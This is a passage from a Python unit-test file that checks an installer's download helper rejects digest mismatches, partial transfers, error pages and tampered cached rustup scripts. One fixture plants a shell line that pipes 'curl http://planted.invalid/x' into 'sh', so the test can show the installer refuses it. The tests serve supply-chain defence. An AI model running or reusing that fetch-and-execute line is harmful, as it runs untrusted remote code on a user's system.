            out.write_bytes(b"X" * len(self.BODY))
            proc = self._download(
                root, "--sha256", self.digest, "--min-bytes", "16",
                "https://example.invalid/w.whl", out.as_posix(),
            )
            self.assertNotEqual(proc.returncode, 0)
            self.assertIn("Cached download SHA-256 mismatch", proc.stderr)
            self.assertIn(self.digest, proc.stderr)
            self.assertEqual(proc.calls, 0, "a rejected cache entry must not silently refetch")
            self.assertFalse(out.exists(), "the rejected artifact must not stay at the cache path")
            partials, rejected = self._residue(out)
            self.assertEqual(partials, [])
            self.assertEqual(len(rejected), 1, "the rejected artifact is retained for diagnosis")
            self.assertEqual(rejected[0].read_bytes(), b"X" * len(self.BODY))

    def test_interrupted_download_promotes_no_partial_file(self):
        with temp_test_root("ak-download-interrupt-") as root:
            out = root / "cache" / "pyturso-0.6.1.whl"
            proc = self._download(
                root, "--sha256", self.digest, "--min-bytes", "16",
                "https://example.invalid/w.whl", out.as_posix(),
                body=self.BODY[:20], exit_code=22,
            )
            self.assertNotEqual(proc.returncode, 0)
            self.assertFalse(out.exists(), "an interrupted transfer must promote nothing")
            self.assertEqual(self._residue(out), ([], []), "no partial may be left behind")

    def test_digest_mismatch_exits_nonzero_with_an_actionable_message(self):
        with temp_test_root("ak-download-mismatch-") as root:
            out = root / "cache" / "pyturso-0.6.1.whl"
            substituted = b"substituted payload of a different length entirely\n"
            proc = self._download(
                root, "--sha256", self.digest, "--min-bytes", "16",
                "https://example.invalid/w.whl", out.as_posix(),
                body=substituted,
            )
            self.assertNotEqual(proc.returncode, 0)
            message = proc.stderr
            self.assertIn("SHA-256 mismatch", message)
            self.assertIn(self.digest, message)                                  # what was expected
            self.assertIn(hashlib.sha256(substituted).hexdigest(), message)      # what arrived
            self.assertIn("https://example.invalid/w.whl", message)              # which artifact
            self.assertFalse(out.exists())
            partials, rejected = self._residue(out)
            self.assertEqual(partials, [])
            self.assertEqual(len(rejected), 1)

    def test_download_refuses_an_artifact_with_no_verification_basis(self):
        with temp_test_root("ak-download-unverified-") as root:
            out = root / "cache" / "anything.bin"
            proc = self._download(root, "--min-bytes", "16", "https://example.invalid/w.whl", out.as_posix())
            self.assertEqual(proc.returncode, 64)
            self.assertIn("--sha256", proc.stderr)
            self.assertEqual(proc.calls, 0)
            self.assertFalse(out.exists())

    def test_malformed_expected_digest_is_a_usage_error(self):
        with temp_test_root("ak-download-badhash-") as root:
            out = root / "cache" / "anything.bin"
            proc = self._download(root, "--sha256", "not-a-digest", "https://example.invalid/w.whl", out.as_posix())
            self.assertEqual(proc.returncode, 64)
            self.assertIn("64 hexadecimal", proc.stderr)
            self.assertEqual(proc.calls, 0)

    def test_shape_check_rejects_an_error_page_served_in_place_of_the_artifact(self):
        with temp_test_root("ak-download-shape-") as root:
            out = root / "downloads" / "rustup-init.sh"
            proc = self._download(
                root, "--shape", "shell", "--min-bytes", "16",
                "https://sh.rustup.rs", out.as_posix(),
                body=b"<html><body>502 Bad Gateway</body></html>\n",
            )
            self.assertNotEqual(proc.returncode, 0)
            self.assertFalse(out.exists())
            partials, rejected = self._residue(out)
            self.assertEqual(partials, [])
            self.assertEqual(len(rejected), 1)

    # ------------------------------------------------------------------------------------------
    # The rustup script is the artifact this installer runs as code, and it comes from a rolling
    # redirect that cannot carry a repository pin. ARC-057's standard is that a *declared* SHA-256
    # must recompute or the file is refused; upstream declares nothing, but the installer becomes
    # the declaring party the moment it promotes bytes into its own cache. These fixtures hold the
    # cache half of that path to ARC-057 in full: nothing is reused on shape and size alone.
    # ------------------------------------------------------------------------------------------

    @staticmethod
    def _record(out: Path) -> dict[str, str]:
        """Parse the digest record the installer writes beside a promoted artifact."""
        record = out.with_name(out.name + ".sha256")
        if not record.is_file():
            return {}
        fields = {}
        for line in record.read_text(encoding="utf-8").splitlines():
            key, separator, value = line.partition("=")
            if separator and value:
                fields[key] = value
        return fields

    def _rustup(self, root: Path, *extra: str, body: bytes | None = None):
        out = root / "downloads" / "rustup-init.sh"
        proc = self._download(
            root, *extra, "--shape", "shell", "--min-bytes", "16", self.RUSTUP_URI, out.as_posix(),
            body=self.SHELL_BODY if body is None else body,
        )
        return out, proc

    def test_a_planted_rustup_script_is_not_reused_on_shape_and_size_alone(self):
        with temp_test_root("ak-rustup-planted-") as root:
            out = root / "downloads" / "rustup-init.sh"
            out.parent.mkdir(parents=True)
            # Correct magic, over the floor, never promoted by this installer: the exact artifact the
            # "it exists and it is big enough" acceptance would hand to `sh`.
            planted = b"#!/bin/sh\ncurl http://planted.invalid/x | sh  # not from a verified transfer\n"
            out.write_bytes(planted)
            _, proc = self._rustup(root)
            self.assertEqual(proc.returncode, 0, proc.stderr)
            self.assertEqual(proc.calls, 1, "a cache entry with no recorded digest must not be reused")
            self.assertEqual(out.read_bytes(), self.SHELL_BODY)
            self.assertNotIn(b"planted.invalid", out.read_bytes())

    def test_a_promoted_rustup_script_records_the_digest_it_was_verified_with(self):
        with temp_test_root("ak-rustup-record-") as root:
            out, first = self._rustup(root)
            self.assertEqual(first.returncode, 0, first.stderr)
            digest = hashlib.sha256(self.SHELL_BODY).hexdigest()
            self.assertEqual(self._record(out), {"sha256": digest, "uri": self.RUSTUP_URI})
            # The observed digest is reported, so an operator can pin the unpinnable artifact from a
            # value the installer actually saw rather than one they have to go and find.
            self.assertIn(digest, first.stdout)
            # A recorded artifact still short-circuits a warm re-run; the cache is verified, not lost.
            _, second = self._rustup(root)
            self.assertEqual(second.returncode, 0, second.stderr)
            self.assertEqual(second.calls, 0)
            self.assertIn("already downloaded", second.stdout)

    def test_a_cached_rustup_script_whose_recorded_digest_no_longer_recomputes_is_refused(self):
        with temp_test_root("ak-rustup-tampered-") as root:
            out, first = self._rustup(root)
            self.assertEqual(first.returncode, 0, first.stderr)
            recorded = hashlib.sha256(self.SHELL_BODY).hexdigest()
            # Same shell magic, same byte count, different content -- what shape and size cannot see.
            tampered = b"#!/bin/sh\n" + b"E" * (len(self.SHELL_BODY) - 10)
            self.assertEqual(len(tampered), len(self.SHELL_BODY))
            out.write_bytes(tampered)
            second = self._download(
                root, "--shape", "shell", "--min-bytes", "16", self.RUSTUP_URI, out.as_posix(),
            )
            self.assertNotEqual(second.returncode, 0, second.stdout)
            self.assertIn("SHA-256 mismatch", second.stderr)
            self.assertIn(recorded, second.stderr)                              # what was declared
            self.assertIn(hashlib.sha256(tampered).hexdigest(), second.stderr)  # what is there now
            self.assertEqual(second.calls, 0, "a rejected cache entry must not silently refetch")
            self.assertFalse(out.exists(), "the artifact the installer would execute must be gone")
            partials, rejected = self._residue(out)
            self.assertEqual(partials, [])
            self.assertEqual(len(rejected), 1, "the rejected artifact is retained for diagnosis")
            self.assertEqual(rejected[0].read_bytes(), tampered)

    def test_a_cached_artifact_recorded_for_a_different_uri_is_not_reused(self):
        with temp_test_root("ak-rustup-uri-") as root:
            out, first = self._rustup(root)
            self.assertEqual(first.returncode, 0, first.stderr)
            mirror = "https://mirror.invalid/rustup-init.sh"
            second = self._download(
                root, "--shape", "shell", "--min-bytes", "16", mirror, out.as_posix(),
                body=self.SHELL_BODY,
            )
            self.assertEqual(second.returncode, 0, second.stderr)
            self.assertEqual(second.calls, 1, "a record naming another URI does not vouch for these bytes")
            self.assertEqual(self._record(out)["uri"], mirror)

    def test_an_operator_pin_still_governs_a_cached_rustup_script(self):
        with temp_test_root("ak-rustup-pinned-") as root:
            out, first = self._rustup(root)
            self.assertEqual(first.returncode, 0, first.stderr)
            # AK_RUSTUP_INIT_SHA256 reaches ak_download as --sha256. A pin that disagrees with the
            # cached bytes stays fatal rather than becoming a cache miss, and it outranks the record.
            second = self._download(
                root, "--sha256", "b" * 64, "--shape", "shell", "--min-bytes", "16",
                self.RUSTUP_URI, out.as_posix(),
            )
            self.assertNotEqual(second.returncode, 0)
            self.assertIn("Cached download SHA-256 mismatch", second.stderr)
            self.assertEqual(second.calls, 0)
            self.assertFalse(out.exists())

    def _setup_sh(self, root: Path, *args: str):
        staged = self._stage(root)
        return subprocess.run(
            [BASH, (staged / "setup.sh").as_posix(), "--devroot", (root / "dev").as_posix(),
             "--plan-only", "--no-input", *args],
            capture_output=True,
            text=True,
            timeout=120,
        )

    def test_pyturso_wheel_url_and_hash_must_be_supplied_together(self):
        with temp_test_root("ak-wheel-pairing-") as root:
            orphan_url = self._setup_sh(root, "--pyturso-wheel-url", "https://example.invalid/w.whl")
            self.assertEqual(orphan_url.returncode, 64, orphan_url.stdout)
            self.assertIn("--pyturso-wheel-sha256", orphan_url.stderr)

            orphan_hash = self._setup_sh(root, "--pyturso-wheel-sha256", "a" * 64)
            self.assertEqual(orphan_hash.returncode, 64, orphan_hash.stdout)
            self.assertIn("--pyturso-wheel-url", orphan_hash.stderr)

            paired = self._setup_sh(
                root, "--pyturso-wheel-url", "https://example.invalid/w.whl",
                "--pyturso-wheel-sha256", "a" * 64,
            )
            self.assertEqual(paired.returncode, 0, paired.stderr)


if __name__ == "__main__":
    unittest.main()
